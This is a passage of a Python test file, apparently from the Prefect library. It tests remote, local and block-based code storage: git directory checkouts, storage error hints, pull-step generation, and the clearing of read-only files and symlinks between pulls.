
        repo = await self._pull(remote, tmp_path, ["flows_a", "flows_c"])

        assert (repo.destination / "flows_c" / "flow.py").exists()

    async def test_pull_code_checks_out_directories_added_at_pinned_commit(
        self, remote: Path, tmp_path: Path
    ):
        sha = _git("rev-parse", "HEAD", cwd=tmp_path / "work")
        await self._pull(remote, tmp_path, ["flows_a"], commit_sha=sha)

        repo = await self._pull(remote, tmp_path, ["flows_b"], commit_sha=sha)

        assert (repo.destination / "flows_b" / "flow.py").exists()

    async def test_pull_code_keeps_directories_checked_out_for_other_runs(
        self, remote: Path, tmp_path: Path
    ):
        first = await self._pull(remote, tmp_path, ["flows_a"])
        # Stands in for a flow run that is using the first set of directories
        in_use = first.destination / "flows_a" / "flow.py"

        second = await self._pull(remote, tmp_path, ["flows_b"])

        assert (second.destination / "flows_b" / "flow.py").exists()
        assert in_use.exists(), "pull_code removed a directory another run uses"

    async def test_pull_code_checks_out_whole_repository_when_directories_are_removed(
        self, remote: Path, tmp_path: Path
    ):
        await self._pull(remote, tmp_path, ["flows_a"])

        repo = await self._pull(remote, tmp_path, None)

        assert (repo.destination / "flows_a" / "flow.py").exists()
        assert (repo.destination / "flows_b" / "flow.py").exists()


class TestRemoteStorageErrorHints:
    """Tests for _get_remote_storage_error_hint pattern matching."""

    @pytest.mark.parametrize(
        "error_message,expected_hint_fragment",
        [
            ("NoSuchBucket: the bucket does not exist", "bucket name and region"),
            ("AccessDenied: you do not have permission", "permissions and credentials"),
            ("403 Forbidden", "permissions and credentials"),
            ("NoSuchKey: the object does not exist", "storage path exists"),
            ("ConnectionError: failed to connect", "network connectivity"),
            ("EndpointConnectionError: cannot reach endpoint", "network connectivity"),
            ("ConnectionRefusedError: connection refused", "network connectivity"),
        ],
    )
    def test_remote_storage_error_hint_patterns(
        self, error_message, expected_hint_fragment
    ):
        exc = Exception(error_message)
        hint = _get_remote_storage_error_hint(exc)
        assert hint is not None
        assert expected_hint_fragment in hint

    def test_remote_storage_error_hint_no_match(self):
        exc = Exception("some unknown error")
        hint = _get_remote_storage_error_hint(exc)
        assert hint is None

    async def test_pull_code_includes_hint_in_error(self, monkeypatch):
        """Integration test: RemoteStorage.pull_code includes the hint in the RuntimeError."""
        rs = RemoteStorage("memory://path/to/directory/")

        mock_mkdir = MagicMock()
        monkeypatch.setattr("pathlib.Path.mkdir", mock_mkdir)

        mock_get = MagicMock()
        mock_get.side_effect = Exception("NoSuchBucket: the bucket does not exist")
        monkeypatch.setattr(rs._filesystem, "get", mock_get)

        with pytest.raises(RuntimeError, match="bucket name and region"):
            await rs.pull_code()


class TestRemoteStorage:
    def test_init(self):
        rs = RemoteStorage("s3://bucket/path")
        assert rs._url == "s3://bucket/path"
        assert rs.pull_interval == 60

    def test_get_required_package_for_scheme(self):
        assert RemoteStorage._get_required_package_for_scheme("s3") == "s3fs"
        assert RemoteStorage._get_required_package_for_scheme("gs") == "gcsfs"
        assert RemoteStorage._get_required_package_for_scheme("unknown") is None

    def test_filesystem(self, monkeypatch):
        mock_filesystem = MagicMock()
        monkeypatch.setattr("fsspec.filesystem", mock_filesystem)

        key = Secret(value="fake")
        secret = Secret(value="fake")
        token = Secret(value="fake")

        rs = RemoteStorage("s3://bucket/path", key=key, secret=secret, token=token)
        rs._filesystem
        mock_filesystem.assert_called_once_with(
            "s3", key="fake", secret="fake", token="fake"
        )

    def test_set_base_path(self):
        rs = RemoteStorage("s3://bucket/path")
        path = Path.cwd() / "new_base_path"
        rs.set_base_path(path)
        assert rs._storage_base_path == path

    def test_destination(self):
        rs = RemoteStorage("s3://bucket/path")
        assert rs.destination == Path.cwd() / Path("bucket") / Path("path")

    async def test_pull_code(self, monkeypatch):
        rs = RemoteStorage("memory://path/to/directory/")

        mock_mkdir = MagicMock()
        monkeypatch.setattr("pathlib.Path.mkdir", mock_mkdir)

        mock_get = MagicMock()
        monkeypatch.setattr(rs._filesystem, "get", mock_get)

        await rs.pull_code()
        mock_mkdir.assert_called_once()
        mock_get.assert_called_once_with(
            "path/to/directory/", str(rs.destination), recursive=True
        )

    async def test_pull_code_fails(self, monkeypatch):
        rs = RemoteStorage("memory://path/to/directory/")

        mock_mkdir = MagicMock()
        monkeypatch.setattr("pathlib.Path.mkdir", mock_mkdir)

        mock_get = MagicMock()
        mock_get.side_effect = Exception("oops")
        monkeypatch.setattr(rs._filesystem, "get", mock_get)

        with pytest.raises(
            RuntimeError,
            match=(
                "Failed to pull contents from remote storage"
                " 'memory://path/to/directory/'"
            ),
        ):
            await rs.pull_code()
        mock_mkdir.assert_called_once()
        mock_get.assert_called_once_with(
            "path/to/directory/", str(rs.destination), recursive=True
        )

    async def test_to_pull_step(self, monkeypatch):
        # saving blocks for this test
        key = Secret(value="fake")
        await key.save(name="aws-access-key-id")
        secret = Secret(value="fake")
        await secret.save(name="aws-secret-access-key")
        token = Secret(value="fake")
        await token.save(name="aws-session-token")

        rs = RemoteStorage(url="s3://bucket/path", key=key, secret=secret, token=token)

        pull_step = rs.to_pull_step()
        assert pull_step == {
            "prefect.deployments.steps.pull_from_remote_storage": {
                "requires": "s3fs",
                "url": "s3://bucket/path",
                "key": "{{ prefect.blocks.secret.aws-access-key-id }}",
                "secret": "{{ prefect.blocks.secret.aws-secret-access-key }}",
                "token": "{{ prefect.blocks.secret.aws-session-token }}",
            }
        }

    def test_to_pull_step_with_unsaved_block_secret(self):
        key = Secret(value="fake")
        secret = Secret(value="fake")

        rs = RemoteStorage(url="s3://bucket/path", key=key, secret=secret)

        with pytest.raises(
            BlockNotSavedError,
            match="Could not generate block placeholder for unsaved block.",
        ):
            rs.to_pull_step()

    def test_eq(self):
        rs1 = RemoteStorage("s3://bucket/path")
        rs2 = RemoteStorage("s3://bucket/path")
        rs3 = RemoteStorage("gs://bucket/path")

        assert rs1 == rs2
        assert rs1 != rs3

    def test_repr(self):
        rs = RemoteStorage("s3://bucket/path")
        assert repr(rs) == "RemoteStorage(url='s3://bucket/path')"


class TestLocalStorage:
    def test_init(self):
        ls = LocalStorage("/path/to/directory", pull_interval=60)
        assert ls._path == Path("/path/to/directory")
        assert ls.pull_interval == 60

    def test_set_base_path(self):
        locals = LocalStorage("/path/to/directory")
        path = Path.cwd() / "new_base_path"
        locals.set_base_path(path)
        assert locals._storage_base_path == path

    def test_destination(self):
        locals = LocalStorage("/path/to/directory")
        assert locals.destination == Path("/path/to/directory")

    def test_to_pull_step(self):
        locals = LocalStorage("/path/to/directory")
        pull_step = locals.to_pull_step()
        assert pull_step == {
            "prefect.deployments.steps.set_working_directory": {
                "directory": "/path/to/directory"
            }
        }

    def test_eq(self):
        local1 = LocalStorage(path="/path/to/local/flows")
        local2 = LocalStorage(path="/path/to/local/flows")
        local3 = LocalStorage(path="C:\\path\\to\\local\\flows")
        assert local1 == local2
        assert local1 != local3

    def test_repr(self):
        local = LocalStorage(path="/path/to/local/flows")
        assert repr(local) == "LocalStorage(path=PosixPath('/path/to/local/flows'))"


class TestBlockStorageAdapter:
    @pytest.fixture
    async def test_block(self):
        class FakeStorageBlock(Block):
            _block_type_slug = "fake-storage-block"

            code: str = dedent(
                """\
                from prefect import flow

                @flow
                def test_flow():
                    return 1
                """
            )

            async def get_directory(self, local_path: str):
                (Path(local_path) / "flows.py").write_text(self.code)

        return FakeStorageBlock()

    async def test_init_with_not_a_block(self):
        class NotABlock:
            looks_around = "nervously"

        with pytest.raises(
            TypeError, match="Expected a block object. Received a 'NotABlock' object."
        ):
            BlockStorageAdapter(block=NotABlock())

    async def test_init_with_wrong_type_of_block(self):
        class NotAStorageBlock(Block):
            _block_type_slug = "not-a-storage-block"

        with pytest.raises(
            ValueError,
            match="Provided block must have a `get_directory` method.",
        ):
            BlockStorageAdapter(block=NotAStorageBlock())

    async def test_pull_code(self, test_block: Block):
        storage = BlockStorageAdapter(block=test_block)
        try:
            await storage.pull_code()
            assert (storage.destination / "flows.py").read_text() == test_block.code
        finally:
            if storage.destination.exists():
                shutil.rmtree(storage.destination)

    async def test_local_filesystem_pull_blocks_runner_until_copy_finishes(
        self, tmp_path: Path, monkeypatch: pytest.MonkeyPatch
    ):
        source = tmp_path / "source"
        source.mkdir()
        (source / "flow.py").write_text("def flow(): pass\n")
        block = LocalFileSystem(basepath=str(source))
        storage = BlockStorageAdapter(block=block)
        storage.set_base_path(tmp_path)
        loop = asyncio.get_running_loop()
        copy_started = threading.Event()
        release_copy = threading.Event()
        callback_executed = threading.Event()
        copy_finished = False
        callback_states: list[bool] = []
        original_copytree = shutil.copytree

        def record_scheduled_callback() -> None:
            callback_states.append(copy_finished)
            callback_executed.set()

        def slow_copytree(*args: Any, **kwargs: Any) -> Any:
            copy_started.set()
            loop.call_soon_threadsafe(record_scheduled_callback)
            if not release_copy.wait(timeout=1):
                raise TimeoutError("The test did not release the blocked copy")
            return original_copytree(*args, **kwargs)

        def release_after_callback_or_timeout() -> None:
            if copy_started.wait(timeout=1):
                callback_executed.wait(timeout=0.5)
                release_copy.set()

        releaser = threading.Thread(target=release_after_callback_or_timeout)
        releaser.start()
        monkeypatch.setattr("prefect.filesystems.copytree", slow_copytree)

        await storage.pull_code()
        copy_finished = True
        await asyncio.sleep(0)
        releaser.join(timeout=1)

        assert not releaser.is_alive()
        assert callback_states == [True]
        assert (storage.destination / "flow.py").is_file()

    async def test_to_pull_step(self, test_block: Block):
        await test_block.save("test-block")
        storage = BlockStorageAdapter(block=test_block)
        pull_step = storage.to_pull_step()
        assert pull_step == {
            "prefect.deployments.steps.pull_with_block": {
                "block_document_name": "test-block",
                "block_type_slug": "fake-storage-block",
            }
        }
        try:
            # test pull step runs
            output = await run_step(pull_step)

            assert (
                Path(output["directory"]) / "flows.py"
            ).read_text() == test_block.code
        finally:
            if "output" in locals() and "directory" in output:
                shutil.rmtree(f"{output['directory']}")

    async def test_to_pull_step_with_unsaved_block(self, test_block: Block):
        storage = BlockStorageAdapter(block=test_block)
        with pytest.raises(
            BlockNotSavedError,
            match=re.escape(
                "Block must be saved with `.save()` before it can be converted to a"
                " pull step."
            ),
        ):
            storage.to_pull_step()

    async def test_set_base_path(self, test_block: Block):
        storage = BlockStorageAdapter(block=test_block)
        new_path = Path("/new/path")
        storage.set_base_path(new_path)
        assert storage._storage_base_path == new_path

    def test_pull_interval_property(self, test_block: Block):
        storage = BlockStorageAdapter(block=test_block, pull_interval=120)
        assert storage.pull_interval == 120

    async def test_destination_property(self, test_block: Block):
        storage = BlockStorageAdapter(block=test_block)
        assert storage.destination == Path.cwd() / storage._name

    async def test_pull_code_existing_destination(self, test_block: Block):
        try:
            storage = BlockStorageAdapter(block=test_block)
            storage.destination.mkdir(
                parents=True, exist_ok=True
            )  # Ensure the destination exists
            await storage.pull_code()
            assert (storage.destination / "flows.py").read_text() == test_block.code
        finally:
            if storage.destination.exists():
                shutil.rmtree(storage.destination)

    async def test_pull_code_clears_readonly_files(self, test_block: Block):
        """Regression test for GitHub issue #21720.

        Git pack files are read-only (0o444). When a block's get_directory uses
        shutil.copytree with dirs_exist_ok=True, the second pull fails because
        copytree cannot overwrite read-only files. BlockStorageAdapter should
        clear the destination before each pull to avoid this.
        """
        try:
            storage = BlockStorageAdapter(block=test_block)

            # First pull to populate the destination
            await storage.pull_code()
            assert (storage.destination / "flows.py").read_text() == test_block.code

            # Simulate read-only git pack files in the destination
            pack_dir = storage.destination / ".git" / "objects" / "pack"
            pack_dir.mkdir(parents=True)
            readonly_file = pack_dir / "pack-abc123.pack"
            readonly_file.write_text("fake pack data")
            readonly_file.chmod(0o444)

            # Second pull should succeed (destination is cleared first)
            await storage.pull_code()
            assert (storage.destination / "flows.py").read_text() == test_block.code
            # The read-only file should be gone since the directory was cleared
            assert not readonly_file.exists()
        finally:
            if storage.destination.exists():
                shutil.rmtree(storage.destination)

    @pytest.mark.skipif(
        sys.platform == "win32",
        reason="Symlink creation requires privileges on Windows",
    )
    async def test_pull_code_clears_directory_symlinks(
        self, test_block: Block, tmp_path: Path
    ):
        storage = BlockStorageAdapter(block=test_block)
        try:
            await storage.pull_code()

            target_dir = tmp_path / "linked-dir-target"
            target_dir.mkdir()
            linked_dir = storage.destination / "linked-dir"
            linked_dir.symlink_to(target_dir, target_is_directory=True)
            assert linked_dir.is_symlink()
            assert linked_dir.is_dir()

            await storage.pull_code()

            assert (storage.destination / "flows.py").read_text() == test_block.code
            assert not linked_dir.exists()
            assert target_dir.exists()
        finally:
            if storage.destination.exists():
                shutil.rmtree(storage.destination)

    async def test_eq_method_same_block(self, test_block: Block):
        storage1 = BlockStorageAdapter(block=test_block)
        storage2 = BlockStorageAdapter(block=test_block)
        assert storage1 == storage2

    async def test_eq_method_different_block(self, test_block: Block):
        class FakeDeploymentStorage(ReadableDeploymentStorage):
            def get_directory(self, *args, **kwargs):
                pass

        storage1 = BlockStorageAdapter(block=test_block)
        storage2 = BlockStorageAdapter(block=FakeDeploymentStorage())
        assert storage1 != storage2

    async def test_eq_method_different_type(self, test_block: Block):
        storage = BlockStorageAdapter(block=test_block)
        assert storage != "NotABlockStorageAdapter"
